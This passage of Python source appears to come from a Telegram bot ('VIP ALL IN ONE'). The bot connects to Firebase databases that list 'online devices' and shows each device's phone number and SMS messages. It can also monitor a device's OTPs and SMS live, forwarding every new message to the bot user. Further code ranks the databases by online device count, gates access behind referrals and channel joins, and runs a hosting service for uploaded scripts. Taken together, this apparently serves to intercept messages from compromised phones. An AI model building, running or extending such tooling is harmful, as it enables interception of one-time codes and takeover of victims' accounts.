                reply_markup=checker_main_keyboard(),
            )
            return
        active_n = dead_n = top_on = 0
        for info in user_map.values():
            try:
                on = int(info.get("online", 0) or 0)
            except (TypeError, ValueError):
                on = 0
            if on > 0:
                active_n += 1
                top_on = max(top_on, on)
            else:
                dead_n += 1
        await context.bot.send_message(
            chat_id=chat_id,
            text=(
                f"📊 <b>Your Stats</b>\n\n"
                f"📦 Saved: <code>{total}</code>\n"
                f"{pe('online')} Active: <code>{active_n}</code>\n"
                f"💀 Dead/0: <code>{dead_n}</code>\n"
                f"🔥 Highest online: <code>{top_on}</code>\n\n"
                f"<b>VIP ALL IN ONE</b>"
            ),
            parse_mode="HTML",
            reply_markup=checker_main_keyboard(),
        )
        return

    # ── Checker admin buttons ──
    if data.startswith("chk_admin_"):
        if user_id not in ADMIN_IDS:
            await _safe_edit_callback_message(q, "⛔ Admin only.", parse_mode="HTML")
            return
        if data == "chk_admin_export":
            await _safe_edit_callback_message(q, "📁 Export started...", parse_mode="HTML", reply_markup=checker_admin_keyboard())
            await handle_export_command(chat_id, user_id)
            return
        if data == "chk_admin_users":
            users = load_checker_users()
            data_dbs = load_user_dbs()
            with_dbs = sum(1 for v in data_dbs.values() if v)
            total_dbs = sum(len(v) for v in data_dbs.values())
            await _safe_edit_callback_message(q, 
                f"👥 <b>Checker Users</b>\n\n"
                f"👤 Total: <code>{len(users)}</code>\n"
                f"📦 With DBs: <code>{with_dbs}</code>\n"
                f"🗄️ DB entries: <code>{total_dbs}</code>\n\n"
                f"<b>VIP ALL IN ONE</b>",
                parse_mode="HTML",
                reply_markup=checker_admin_keyboard(),
            )
            return
        if data == "chk_admin_broadcast":
            await _safe_edit_callback_message(q, 
                "📢 <b>Broadcast</b>\n\nUse: <code>/broadcast Your message</code>",
                parse_mode="HTML",
                reply_markup=checker_admin_keyboard(),
            )
            return
        if data == "chk_admin_adminstats":
            data_dbs = load_user_dbs()
            unique_dbs = {}
            for uid, dbs in data_dbs.items():
                for db_url, info in dbs.items():
                    try:
                        on = int(info.get("online", 0) or 0)
                        tot = int(info.get("total", 0) or 0)
                    except (TypeError, ValueError):
                        on, tot = 0, 0
                    if db_url not in unique_dbs or on > unique_dbs[db_url][1]:
                        unique_dbs[db_url] = (tot, on)
            active = [(u, t, o) for u, (t, o) in unique_dbs.items() if o > 0]
            active.sort(key=lambda x: x[2], reverse=True)
            text = (
                f"🛡 <b>Checker Admin Stats</b>\n\n"
                f"👥 Users with data: <code>{len(data_dbs)}</code>\n"
                f"🗄️ Unique DBs: <code>{len(unique_dbs)}</code>\n"
                f"{pe('online')} Active: <code>{len(active)}</code>\n"
                f"💀 Dead/0: <code>{len(unique_dbs) - len(active)}</code>\n\n"
                f"<b>Top 10:</b>\n"
            )
            for i, (db, tot, on) in enumerate(active[:10], 1):
                text += f"{i}. <code>{db}</code>\n   🟢 <code>{on}</code> / 📦 <code>{tot}</code>\n"
            text += "\n<b>VIP ALL IN ONE</b>"
            await _safe_edit_callback_message(q, 
                text, parse_mode="HTML", disable_web_page_preview=True,
                reply_markup=checker_admin_keyboard(),
            )
            return


# ============================================================
# MENU CALLBACK
# ============================================================
async def menu_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    await q.answer()

    if q.data == "force_verify":
        await force_verify_callback(update, context)
        return

    if not await _require_access(update, context, edit_target=q.message):
        uid_check = q.from_user.id
        if uid_check in sms_monitor_state and uid_check not in ADMIN_IDS:
            stop_sms_monitor(uid_check)
        return

    uid = q.from_user.id
    touch_sms_monitor(uid)

    data = q.data
    sess = user_sessions.get(uid)

    if not sess:
        await _safe_edit_callback_message(q, 
            "⚠️ Session expired.\n\nSend /start again.",
            reply_markup=connect_inline_kb())
        return

    if data == "manage_firebase":
        # Users cannot manage Firebase — admin-only via Admin Panel
        if uid not in ADMIN_IDS:
            await _safe_edit_callback_message(q, 
                "⚠️ *Manage Firebase users ke liye band hai.*\n\n"
                "Sirf admin global Firebase add/manage karta hai.\n"
                "Aap *GENERATE NUMBER* use karo.",
                parse_mode="Markdown",
                reply_markup=InlineKeyboardMarkup([
                    [InlineKeyboardButton("GENERATE NUMBER", callback_data="generate_number")],
                    [InlineKeyboardButton("MAIN MENU", callback_data="main_home")],
                ]))
            return
        context.user_data["awaiting_url"] = False
        sess["awaiting_fb_add"] = False
        await _safe_edit_callback_message(q, 
            f"🔗 *Manage Firebase*\n\n"
            f"Connected: {len(sess.get('fb_list', []))}/{MAX_FIREBASES}\n"
            f"Choose an action:",
            parse_mode="Markdown", reply_markup=manage_fb_kb(uid))
        return

    if data == "menu_back":
        stop_sms_monitor(uid)
        context.user_data["awaiting_url"] = False
        sess["awaiting_fb_add"] = False
        if not sess.get("fb_list"):
            await _safe_edit_callback_message(q, 
                f"◆ <b>VIP ALL IN ONE BOT</b>\n"
                f"━━━━━━━━━━━━━━━━━━━━━━\n\n"
                f"Choose a section 👇",
                parse_mode="HTML",
                reply_markup=main_home_kb(uid),
            )
            return
        await _safe_edit_callback_message(q, 
            f"🔗 *Connected Firebase*\n\n"
            f"📊 Total: {len(sess['fb_list'])}/{MAX_FIREBASES}\n\n"
            "Tap a Firebase to fetch online devices.",
            parse_mode="Markdown", reply_markup=manage_fb_kb(uid))
        return

    if data == "scan_active":
        stop_sms_monitor(uid)
        await _safe_edit_callback_message(q, "⏳ Scanning online devices...")
        await scan_and_show(update, context, edit_target=q.message)
        return

    if data == "device_list":
        # Don't stop monitor - show current device info
        uid = q.from_user.id
        touch_sms_monitor(uid)  # Keep monitor active
        
        current_device = sess.get("current_device")
        if current_device:
            # Show current device info
            await _show_device_view(q, sess, current_device)
        else:
            # No current device, show device list
            if not sess.get("devices"):
                await q.answer("No cached scan. Refreshing...", show_alert=False)
                await scan_and_show(update, context, edit_target=q.message)
                return
            if len(sess.get("devices", {})) <= 1:
                await _safe_edit_callback_message(q, "⏳ Scanning online devices...")
                await scan_and_show(update, context, edit_target=q.message)
                return
            await _show_cached_device_list(q, sess)
        return

    if data.startswith("scan_fb:"):
        stop_sms_monitor(uid)
        try:
            idx = int(data.split(":", 1)[1])
            if idx < 0 or idx >= len(sess.get("fb_list", [])):
                await q.answer("Invalid Firebase.", show_alert=True)
                return
            await _safe_edit_callback_message(q, "⏳ Scanning this Firebase...")
            await scan_and_show(update, context, edit_target=q.message, fb_idx=idx)
        except Exception as e:
            logger.error(f"scan firebase: {e}")
            await _safe_edit_callback_message(q, "❌ Scan failed. Please try again.")
        return

    if data.startswith("delete_fb:"):
        try:
            idx = int(data.split(":", 1)[1])
            fb_list = sess.get("fb_list", [])
            if idx < 0 or idx >= len(fb_list):
                await q.answer("Invalid Firebase.", show_alert=True)
                return
            removed = fb_list.pop(idx)
            fb_list = [(url, f"FB{i+1}") for i, (url, _) in enumerate(fb_list)]
            sess["fb_list"] = fb_list
            sess["active_fb_idx"] = min(sess.get("active_fb_idx", 0),
                                          max(0, len(fb_list) - 1))
            sess["devices"] = {}
            stop_sms_monitor(uid)
            await _safe_edit_callback_message(q, 
                f"🗑️ *Firebase Deleted*\n\n"
                f"Removed: `{removed[1]}`\n"
                f"Remaining: {len(fb_list)}/{MAX_FIREBASES}",
                parse_mode="Markdown",
                reply_markup=manage_fb_kb(uid) if fb_list else connect_inline_kb())
        except Exception as e:
            logger.error(f"delete firebase: {e}")
            await _safe_edit_callback_message(q, "❌ Delete failed.")
        return

    if data.startswith("fbnoop:"):
        try:
            idx = int(data.split(":", 1)[1])
            fb_list = sess.get("fb_list", [])
            if 0 <= idx < len(fb_list):
                sess["active_fb_idx"] = idx
                await q.answer(f"Opening {fb_list[idx][1]}...")
                await _safe_edit_callback_message(q, 
                    f"⏳ Scanning {fb_list[idx][1]} for online devices...",
                    parse_mode="Markdown")
                await scan_and_show(update, context, edit_target=q.message, fb_idx=idx)
            else:
                await q.answer("Invalid Firebase.", show_alert=True)
        except Exception as e:
            logger.error(f"open firebase: {e}")
            await q.answer("Firebase scan failed.", show_alert=True)
        return

    if data == "noop":
        await q.answer(f"Page {sess.get('device_page', 0)+1}")
        return

    if data.startswith("devpage:"):
        try:
            page = int(data.split(":", 1)[1])
            devices = sess.get("devices", {})
            items = list(devices.items())[:80]
            total_pages = max(1, (len(items) + DEVICES_PER_PAGE - 1) // DEVICES_PER_PAGE)
            if page < 0 or page >= total_pages:
                await q.answer("Invalid page.", show_alert=True)
                return
            sess["device_page"] = page
            await _show_cached_device_list(q, sess)
        except Exception as e:
            logger.error(f"device page: {e}")
            await q.answer("Page change failed.", show_alert=True)
        return

    if data.startswith("dev:"):
        device_id = data.split(":", 1)[1]
        await _show_device_view(q, sess, device_id)
        return

    if data.startswith("sms_refresh:") or data.startswith("sms:"):
        device_id = data.split(":", 1)[1]
        info = sess.get("devices", {}).get(device_id, {})
        if not info:
            parsed_tag, parsed_cid = _parse_prefixed(device_id)
            fb_url = _find_fb_url_by_tag(uid, parsed_tag)
            if fb_url:
                info = {
                    "fb_url": fb_url,
                    "fb_tag": parsed_tag,
                    "real_cid": parsed_cid,
                    "phone": "",
                    "online": True,
                    "raw": {},
                }
                sess.setdefault("devices", {})[device_id] = info
            else:
                await q.answer("Device not found. Please REFRESH.", show_alert=True)
                return
        if data.startswith("sms_refresh:"):
            sess.setdefault("sms_last_updated", {})[device_id] = datetime.now().strftime("%I:%M %p")
        updated_at = sess.get("sms_last_updated", {}).get(device_id)
        await _show_sms_safe(q, info, device_id, updated_at=updated_at)
        return

    if data == "smsmon_stop_all":
        stop_sms_monitor(uid)
        try:
            await q.answer("OTP monitor stopped", show_alert=False)
        except Exception:
            pass
        set_mode(uid, None)
        await _safe_edit_callback_message(
            q,
            f"{pe('check')} OTP / SMS monitor <b>stopped</b>.\nBack to main menu.",
            parse_mode="HTML",
            reply_markup=main_home_kb(uid),
        )
        return

    if data.startswith("smsmon_stop:"):
        stop_sms_monitor(uid)
        device_id = data.split(':', 1)[1]
        await _show_device_view(q, sess, device_id)
        return

    if data.startswith("smsmon:"):
        device_id = data.split(":", 1)[1]
        info = sess.get("devices", {}).get(device_id, {})
        if not info:
            parsed_tag, parsed_cid = _parse_prefixed(device_id)
            fb_url = _find_fb_url_by_tag(uid, parsed_tag)
            if fb_url:
                info = {
                    "fb_url": fb_url,
                    "fb_tag": parsed_tag,
                    "real_cid": parsed_cid,
                    "phone": "",
                    "online": True,
                    "raw": {},
                }
                sess.setdefault("devices", {})[device_id] = info
            else:
                await q.answer("Device not found.", show_alert=True)
                return
        phone = info.get("phone") or "N/A"
        stop_sms_monitor(uid)
        baseline_fingerprints = set()
        try:
            baseline_pairs = await fetch_last_sms(
                info.get("fb_url", ""), info.get("real_cid", device_id), limit=50)
            baseline_fingerprints = {
                _msg_fingerprint(key, message) for key, message in baseline_pairs}
        except Exception as exc:
            logger.warning("manual SMS baseline unavailable: %s", exc)
        start_sms_monitor(
            context.bot, uid, q.message.chat_id, device_id,
            baseline_fingerprints=baseline_fingerprints,
            fb_url=info.get("fb_url", ""))
        await _safe_edit_callback_message(q, 
            "📨 *SMS Monitor Started*\n\n"
            f"📱 *Device:* `{info.get('real_cid', device_id)}`\n"
            f"📞 *Number:* `{phone}`\n\n"
            "⏱️ *Duration:* 5 minutes\n"
            "⚡ *Speed:* 1 sec polling\n\n"
            "🔔 Har naya SMS turant yahan forward hoga.",
            parse_mode="Markdown",
            reply_markup=sms_monitor_kb(device_id))
        state = sms_monitor_state.get(uid)
        if state is not None:
            state["monitor_message_id"] = q.message.message_id
        return


# ============================================================
# SCAN HELPER
# ============================================================
async def scan_and_show(update, context, edit_target=None, fb_idx=None):
    uid = update.effective_user.id
    sess = user_sessions.get(uid)
    if not sess or not sess.get("fb_list"):
        if edit_target:
            await edit_target.edit_text(f"{pe('warn')} No Firebase connected. Send /start.")
        return
    if fb_idx is not None:
        sess["active_fb_idx"] = fb_idx
    prefetched = sess.pop("prefetched", {})
    devices_task = fetch_devices_all_firebases(
        sess["fb_list"], only_online=True, prefetched=prefetched)
    counts_task = fetch_counts_all_firebases(
        sess["fb_list"], prefetched=prefetched)
    devices, (online_count, offline_count, per_fb) = await asyncio.gather(
        devices_task, counts_task)
    online_count = len(devices)
    total_count = online_count + offline_count
    sess["devices"] = devices
    sess["mode"] = "online"
    sess["device_page"] = 0
    sess["online_count"] = online_count
    sess["offline_count"] = offline_count
    sess["total_count"] = total_count
    text = (f"📞 *DEVICES INFO*\n\n"
            f"🟢 ONLINE : {online_count}\n"
            f"🔴 OFFLINE : {offline_count}\n"
            f"📊 TOTAL : {total_count}\n"
            f"🔗 Firebase: {len(sess['fb_list'])}\n\n"
            "Tap a device below.")
    markup = (device_list_kb(devices, mode="online", page=0)
              if devices else firebase_connected_kb(uid))
    if edit_target:
        await edit_target.edit_text(text, parse_mode="Markdown", reply_markup=markup)
    else:
        await update.effective_message.reply_text(
            text, parse_mode="Markdown", reply_markup=markup)


# ============================================================
# MAINTENANCE LOOP
# ============================================================
async def _maintenance_loop(bot):
    loop_count = 0
    while True:
        try:
            await asyncio.sleep(ACCESS_CHECK_INTERVAL)
            loop_count += 1
            if loop_count % max(1, CLEANUP_INTERVAL // ACCESS_CHECK_INTERVAL) == 0:
                gc.collect()
            for uid, task in list(sms_monitor_tasks.items()):
                if task.done():
                    sms_monitor_tasks.pop(uid, None)
            for uid, task in list(admin_panel_live_tasks.items()):
                if task.done():
                    admin_panel_live_tasks.pop(uid, None)

            now = time.time()
            for uid in list(sms_monitor_state.keys()):
                if uid in ADMIN_IDS:
                    continue
                if not has_access(uid):
                    logger.info("[MONITOR] auto-stop uid=%s reason=access_expired", uid)
                    stop_sms_monitor(uid)
                    try:
                        await bot.send_message(
                            chat_id=uid,
                            text=_bold_blockquote(
                                "⛔ 𝗠𝗢𝗡𝗜𝗧𝗢𝗥 𝗦𝗧𝗢𝗣𝗣𝗘𝗗\n\n"
                                "⚠️ 𝗬𝗼𝘂𝗿 𝗮𝗰𝗰𝗲𝘀𝘀 𝗵𝗮𝘀 𝗲𝘅𝗽𝗶𝗿𝗲𝗱.\n\n"
                                "🔗 𝗥𝗲𝗳𝗲𝗿 𝗳𝗿𝗶𝗲𝗻𝗱𝘀 𝘁𝗼 𝗴𝗲𝘁 𝗺𝗼𝗿𝗲 𝗮𝗰𝗰𝗲𝘀𝘀.\n"
                                "📌 𝗦𝗲𝗻𝗱 /start 𝘁𝗼 𝗿𝗲𝘀𝘁𝗮𝗿𝘁."),
                            parse_mode="HTML",
                            reply_markup=connect_inline_kb())
                    except Exception as exc:
                        logger.info("could not notify revoked monitor %s: %s", uid, exc)

            if REQUIRED_CHANNELS:
                for uid in list(known_users):
                    joined, missing = await _check_required_channels(bot, uid)
                    previous = user_access_state.get(uid)
                    user_access_state[uid] = joined
                    if previous is True and not joined:
                        verified_access_users.discard(uid)
                        if uid in sms_monitor_state and uid not in ADMIN_IDS:
                            logger.info("[MONITOR] auto-stop uid=%s reason=channel_leave", uid)
                            stop_sms_monitor(uid)
                        referrer_id = await check_referred_user_left(uid)
                        if referrer_id:
                            try:
                                await bot.send_message(
                                    chat_id=referrer_id,
                                    text=_bold_blockquote(
                                        "⚠️ 𝗔𝗖𝗖𝗘𝗦𝗦 𝗥𝗘𝗩𝗢𝗞𝗘𝗗\n\n"
                                        "👤 𝗔 𝗿𝗲𝗳𝗲𝗿𝗿𝗲𝗱 𝘂𝘀𝗲𝗿 𝗹𝗲𝗳𝘁 𝘁𝗵𝗲 𝗰𝗵𝗮𝗻𝗻𝗲𝗹\n\n"
                                        "📌 𝗥𝗲𝗮𝘀𝗼𝗻 : Channel Leave\n\n"
                                        "🎁 𝗥𝗘𝗙𝗘𝗥 𝗔𝗚𝗔𝗜𝗡 𝗧𝗢 𝗚𝗘𝗧 𝗔𝗖𝗖𝗘𝗦𝗦"),
                                    parse_mode="HTML")
                            except Exception as exc:
                                logger.info(
                                    "could not notify referrer %s: %s", referrer_id, exc)
                            if referrer_id in sms_monitor_state and referrer_id not in ADMIN_IDS:
                                logger.info(
                                    "[MONITOR] auto-stop referrer uid=%s reason=referral_revoked",
                                    referrer_id)
                                stop_sms_monitor(referrer_id)
                        try:
                            await bot.send_message(
                                chat_id=uid,
                                text=_bold_blockquote(
                                    "⚠️ 𝗔??𝗖𝗘𝗦𝗦 𝗥𝗘𝗦𝗧𝗥𝗜𝗖𝗧𝗘𝗗\n\n"
                                    "📌 𝗥𝗲𝗮𝘀𝗼𝗻 : Channel Leave\n\n"
                                    "🔗 𝗥𝗲𝗷𝗼𝗶𝗻 𝗮𝗹𝗹 𝗰𝗵𝗮𝗻𝗻𝗲𝗹𝘀 𝘁𝗼 𝗰𝗼𝗻𝘁𝗶𝗻𝘂𝗲."),
                                parse_mode="HTML",
                                reply_markup=_force_join_kb())
                            logger.info("access restricted uid=%s (channel leave)", uid)
                        except Exception as exc:
                            logger.info("could not notify restricted %s: %s", uid, exc)
        except asyncio.CancelledError:
            raise
        except Exception as e:
            logger.error(f"maintenance: {e}")


# ============================================================
# SHUTDOWN
# ============================================================
async def _post_stop(app):
    for task in list(sms_monitor_tasks.values()):
        if not task.done():
            task.cancel()
    if sms_monitor_tasks:
        await asyncio.gather(*sms_monitor_tasks.values(), return_exceptions=True)
    sms_monitor_tasks.clear()
    sms_monitor_state.clear()
    for task in list(admin_panel_live_tasks.values()):
        if not task.done():
            task.cancel()
    if admin_panel_live_tasks:
        await asyncio.gather(*admin_panel_live_tasks.values(), return_exceptions=True)
    admin_panel_live_tasks.clear()
    logger.info("Monitor loops cancelled.")


async def _telegram_error_handler(update: object, context: ContextTypes.DEFAULT_TYPE):
    error = context.error
    logger.error(
        "telegram handler error update=%s: %s",
        type(update).__name__, error,
        exc_info=(type(error), error, error.__traceback__) if error else None)



# ============================================================

# ============================================================
# BOT HOSTING — full rewrite from VIPHOSTING_ban_unban engine
# Upload .py/.js/.zip · run/stop · ban/unban · sub limits · approval
# ============================================================
import sqlite3  # hosting DB

HOST_UPLOAD_DIR = os.getenv("HOST_UPLOAD_DIR", "upload_bots")
HOST_DB_PATH = os.getenv("HOST_DB_PATH", os.path.join("inf", "host_bot_data.db"))
HOST_FREE_LIMIT = int(os.getenv("HOST_FREE_LIMIT", "3"))
HOST_SUB_LIMIT = int(os.getenv("HOST_SUB_LIMIT", "15"))
HOST_ADMIN_LIMIT = 99999
HOST_MAX_UPLOAD_MB = 20
os.makedirs(HOST_UPLOAD_DIR, exist_ok=True)
os.makedirs(os.path.dirname(HOST_DB_PATH) or ".", exist_ok=True)

host_bot_scripts: Dict[str, dict] = {}
host_pending: Dict[str, dict] = {}
host_banned: Set[int] = set()
host_subscriptions: Dict[int, datetime] = {}
host_user_files: Dict[int, List[Tuple[str, str]]] = {}

HOST_PIP_MAP = {
    "telebot": "pyTelegramBotAPI",
    "telegram": "python-telegram-bot",
    "aiogram": "aiogram",
    "pyrogram": "pyrogram",
    "telethon": "telethon",
    "requests": "requests",
    "bs4": "beautifulsoup4",
    "beautifulsoup4": "beautifulsoup4",
    "pillow": "Pillow",
    "PIL": "Pillow",
    "cv2": "opencv-python",
    "yaml": "PyYAML",
    "dotenv": "python-dotenv",
    "pandas": "pandas",
    "numpy": "numpy",
    "flask": "Flask",
    "psutil": "psutil",
    "aiohttp": "aiohttp",
    "httpx": "httpx",
    "fastapi": "fastapi",
    "uvicorn": "uvicorn",
    "selenium": "selenium",
    "lxml": "lxml",
    "openpyxl": "openpyxl",
    "colorama": "colorama",
    "tqdm": "tqdm",
    "rich": "rich",
    "cryptography": "cryptography",
    "pycryptodome": "pycryptodome",
    "Crypto": "pycryptodome",
    "socks": "PySocks",
    "aiohttp_socks": "aiohttp-socks",
    "motor": "motor",
    "pymongo": "pymongo",
    "redis": "redis",
    "sqlalchemy": "SQLAlchemy",
    "qrcode": "qrcode",
    "pytz": "pytz",
    "dateutil": "python-dateutil",
    "cloudscraper": "cloudscraper",
    "undetected_chromedriver": "undetected-chromedriver",
    "fake_useragent": "fake-useragent",
    "user_agent": "user-agent",
}


def _host_db():
    conn = sqlite3.connect(HOST_DB_PATH, timeout=30, check_same_thread=False)
    conn.row_factory = sqlite3.Row
    return conn


def host_init_db():
    conn = _host_db()
    c = conn.cursor()
    c.execute(
        "CREATE TABLE IF NOT EXISTS host_subscriptions "
        "(user_id INTEGER PRIMARY KEY, expiry TEXT)"
    )
    c.execute(
        "CREATE TABLE IF NOT EXISTS host_user_files "
        "(user_id INTEGER, file_name TEXT, file_type TEXT, "
        "PRIMARY KEY (user_id, file_name))"
    )
    c.execute(
        "CREATE TABLE IF NOT EXISTS host_banned "
        "(user_id INTEGER PRIMARY KEY, banned_at TEXT)"
    )
    c.execute(
        """CREATE TABLE IF NOT EXISTS host_pending (
            approval_id TEXT PRIMARY KEY,
            user_id INTEGER,
            file_name TEXT,
            file_type TEXT,
            file_path TEXT,
            user_folder TEXT,
            is_zip INTEGER DEFAULT 0,
            timestamp REAL,
            username TEXT
        )"""
    )
    conn.commit()
    conn.close()


def host_load_data():
    global host_banned, host_subscriptions, host_user_files, host_pending
    try:
        host_init_db()
        conn = _host_db()
        c = conn.cursor()
        host_banned = {int(r[0]) for r in c.execute("SELECT user_id FROM host_banned")}
        host_subscriptions = {}
        for uid, exp in c.execute("SELECT user_id, expiry FROM host_subscriptions"):
            try:
                host_subscriptions[int(uid)] = datetime.fromisoformat(exp)
            except Exception:
                pass
        host_user_files = {}
        for uid, fn, ft in c.execute(
            "SELECT user_id, file_name, file_type FROM host_user_files"
        ):
            host_user_files.setdefault(int(uid), []).append((fn, ft))
        host_pending = {}
        for row in c.execute(
            "SELECT approval_id,user_id,file_name,file_type,file_path,"
            "user_folder,is_zip,timestamp,username FROM host_pending"
        ):
            aid = row[0]
            if os.path.isfile(row[4]):
                host_pending[aid] = {
                    "user_id": int(row[1]),
                    "file_name": row[2],
                    "file_type": row[3],
                    "file_path": row[4],
                    "user_folder": row[5],
                    "is_zip": bool(row[6]),
                    "timestamp": row[7] or time.time(),
                    "username": row[8] or "",
                }
        conn.close()
        logger.info(
            "Hosting loaded: files=%s banned=%s pending=%s",
            sum(len(v) for v in host_user_files.values()),
            len(host_banned),
            len(host_pending),
        )
    except Exception as e:
        logger.error("host_load_data: %s", e)


try:
    host_load_data()
except Exception:
    pass


def host_user_folder(uid: int) -> str:
    """Always absolute user folder — avoids cwd-relative double paths."""
    base = HOST_UPLOAD_DIR
    if not os.path.isabs(base):
        base = os.path.abspath(base)
    f = os.path.join(base, str(uid))
    os.makedirs(f, exist_ok=True)
    return os.path.abspath(f)


def host_resolve_script(owner: int, fn: str) -> Tuple[str, str]:
    """Return (abs_path, abs_folder) for a stored filename. basename-only safety."""
    folder = host_user_folder(owner)
    name = os.path.basename((fn or "").replace("\\", "/").strip()) or (fn or "")
    # if legacy DB stored relative multi-segment path, peel to basename
    if not name or name in (".", ".."):
        name = os.path.basename(fn or "script.py")
    path = os.path.abspath(os.path.join(folder, name))
    # never escape user folder
    if not path.startswith(folder + os.sep) and path != folder:
        path = os.path.abspath(os.path.join(folder, os.path.basename(name)))
    return path, folder


def host_file_limit(uid: int) -> int:
    if uid in ADMIN_IDS:
        return HOST_ADMIN_LIMIT
    exp = host_subscriptions.get(int(uid))
    if exp and exp > datetime.now():
        return HOST_SUB_LIMIT
    return HOST_FREE_LIMIT


def host_file_count(uid: int) -> int:
    return len(host_user_files.get(int(uid), []))


def host_is_banned(uid: int) -> bool:
    return int(uid) in host_banned


def host_ban(uid: int) -> bool:
    uid = int(uid)
    if uid in ADMIN_IDS or uid == OWNER_ID:
        return False
    host_banned.add(uid)
    try:
        conn = _host_db()
        conn.execute(
            "INSERT OR REPLACE INTO host_banned(user_id,banned_at) VALUES(?,?)",
            (uid, datetime.now().isoformat()),
        )
        conn.commit()
        conn.close()
    except Exception as e:
        logger.warning("host_ban db: %s", e)
    # stop all scripts
    for fn, _ft in list(host_user_files.get(uid, [])):
        host_kill_script(uid, fn)
    return True


def host_unban(uid: int) -> bool:
    uid = int(uid)
    if uid not in host_banned:
        return False
    host_banned.discard(uid)
    try:
        conn = _host_db()
        conn.execute("DELETE FROM host_banned WHERE user_id=?", (uid,))
        conn.commit()
        conn.close()
    except Exception as e:
        logger.warning("host_unban db: %s", e)
    return True


def host_save_sub(uid: int, expiry: datetime):
    uid = int(uid)
    host_subscriptions[uid] = expiry
    try:
        conn = _host_db()
        conn.execute(
            "INSERT OR REPLACE INTO host_subscriptions(user_id,expiry) VALUES(?,?)",
            (uid, expiry.isoformat()),
        )
        conn.commit()
        conn.close()
    except Exception as e:
        logger.warning("host_save_sub: %s", e)


def host_remove_sub(uid: int):
    uid = int(uid)
    host_subscriptions.pop(uid, None)
    try:
        conn = _host_db()
        conn.execute("DELETE FROM host_subscriptions WHERE user_id=?", (uid,))
        conn.commit()
        conn.close()
    except Exception as e:
        logger.warning("host_remove_sub: %s", e)


def host_add_file_db(uid: int, fn: str, ft: str):
    uid = int(uid)
    lst = host_user_files.setdefault(uid, [])
    if not any(x[0] == fn for x in lst):
        lst.append((fn, ft))
    try:
        conn = _host_db()
        conn.execute(
            "INSERT OR REPLACE INTO host_user_files(user_id,file_name,file_type) VALUES(?,?,?)",
            (uid, fn, ft),
        )
        conn.commit()
        conn.close()
    except Exception as e:
        logger.warning("host_add_file_db: %s", e)


def host_remove_file_db(uid: int, fn: str):
    uid = int(uid)
    host_user_files[uid] = [x for x in host_user_files.get(uid, []) if x[0] != fn]
    try:
        conn = _host_db()
        conn.execute(
            "DELETE FROM host_user_files WHERE user_id=? AND file_name=?",
            (uid, fn),
        )
        conn.commit()
        conn.close()
    except Exception as e:
        logger.warning("host_remove_file_db: %s", e)


def host_script_key(owner: int, fn: str) -> str:
    return f"{owner}_{fn}"


def host_is_running(owner: int, fn: str) -> bool:
    key = host_script_key(owner, fn)
    info = host_bot_scripts.get(key)
    if not info or not info.get("process"):
        return False
    pr = info["process"]
    try:
        if psutil:
            p = psutil.Process(pr.pid)
            alive = p.is_running() and p.status() != psutil.STATUS_ZOMBIE
        else:
            alive = pr.poll() is None
        if not alive:
            host_kill_script(owner, fn)
        return alive
    except Exception:
        host_kill_script(owner, fn)
        return False


def host_kill_script(owner: int, fn: str):
    key = host_script_key(owner, fn)
    info = host_bot_scripts.pop(key, None)
    if not info:
        return
    try:
        lf = info.get("log_file")
        if lf and hasattr(lf, "close") and not lf.closed:
            try:
                lf.close()
            except Exception:
                pass
        pr = info.get("process")
        if pr and getattr(pr, "pid", None):
            if psutil:
                try:
                    parent = psutil.Process(pr.pid)
                    for ch in parent.children(recursive=True):
                        try:
                            ch.terminate()
                        except Exception:
                            try:
                                ch.kill()
                            except Exception:
                                pass
                    try:
                        parent.terminate()
                    except Exception:
                        try:
                            parent.kill()
                        except Exception:
                            pass
                except Exception:
                    try:
                        pr.kill()
                    except Exception:
                        pass
            else:
                try:
                    pr.kill()
                except Exception:
                    pass
    except Exception as e:
        logger.warning("host_kill_script: %s", e)


def host_pip_install(mod: str) -> Tuple[bool, str]:
    pkg = HOST_PIP_MAP.get(mod, HOST_PIP_MAP.get(mod.lower(), mod))
    if pkg is None:
        return False, "stdlib"
    # skip obvious stdlib
    stdlib = {
        "os", "sys", "re", "json", "time", "asyncio", "logging", "threading",
        "subprocess", "pathlib", "datetime", "collections", "typing", "math",
        "random", "hashlib", "base64", "uuid", "copy", "functools", "itertools",
        "traceback", "io", "csv", "sqlite3", "html", "urllib", "http", "email",
        "multiprocessing", "queue", "signal", "tempfile", "shutil", "glob",
        "struct", "enum", "dataclasses", "contextlib", "abc", "secrets",
    }
    if mod in stdlib or mod.lower() in stdlib:
        return False, "stdlib"
    try:
        r = subprocess.run(
            [sys.executable, "-m", "pip", "install", "--upgrade", pkg],
            capture_output=True,
            text=True,
            timeout=240,
        )
        if r.returncode == 0:
            return True, pkg
        return False, (r.stderr or r.stdout or "")[:400]
    except Exception as e:
        return False, str(e)[:200]


def host_install_requirements_file(folder: str) -> List[str]:
    """Install from requirements.txt if present. Returns installed list notes."""
    notes = []
    req = os.path.join(folder, "requirements.txt")
    if not os.path.isfile(req):
        return notes
    try:
        r = subprocess.run(
            [sys.executable, "-m", "pip", "install", "-r", req],
            capture_output=True,
            text=True,
            timeout=300,
            cwd=folder,
        )
        if r.returncode == 0:
            notes.append("requirements.txt OK")
        else:
            notes.append(f"requirements.txt partial: {(r.stderr or '')[:120]}")
    except Exception as e:
        notes.append(f"requirements.txt err: {e}")
    return notes


def host_scan_imports(path: str) -> List[str]:
    """Collect top-level import names from a python file."""
    mods = []
    try:
        with open(path, "r", encoding="utf-8", errors="ignore") as fh:
            src = fh.read(200000)
    except Exception:
        return mods
    for m in re.finditer(r"^\s*(?:from|import)\s+([A-Za-z_][\w]*)", src, re.M):
        mods.append(m.group(1))
    # unique preserve order
    seen = set()
    out = []
    for m in mods:
        if m not in seen:
            seen.add(m)
            out.append(m)
    return out


def host_preinstall_deps(path: str, folder: str) -> str:
    """Install requirements.txt + mapped imports before run."""
    notes = host_install_requirements_file(folder)
    for mod in host_scan_imports(path):
        if mod in HOST_PIP_MAP or mod.lower() in HOST_PIP_MAP:
            ok, info = host_pip_install(mod)
            if ok:
                notes.append(f"+{info}")
    return ", ".join(notes[:12]) if notes else ""


def host_start_script(path: str, owner: int, folder: str, fn: str) -> Tuple[bool, str]:
    """Start python script with auto dependency install + multi retry."""
    fn = os.path.basename(fn or path or "script.py")
    # re-resolve against absolute user folder (fixes doubled relative paths)
    path, folder = host_resolve_script(owner, fn)
    if host_is_running(owner, fn):
        return False, "already running"
    if not os.path.isfile(path):
        # last chance: search folder for matching name
        alt = os.path.join(folder, fn)
        if os.path.isfile(alt):
            path = alt
        else:
            return False, f"file missing: {path}"

    pre = host_preinstall_deps(path, folder)

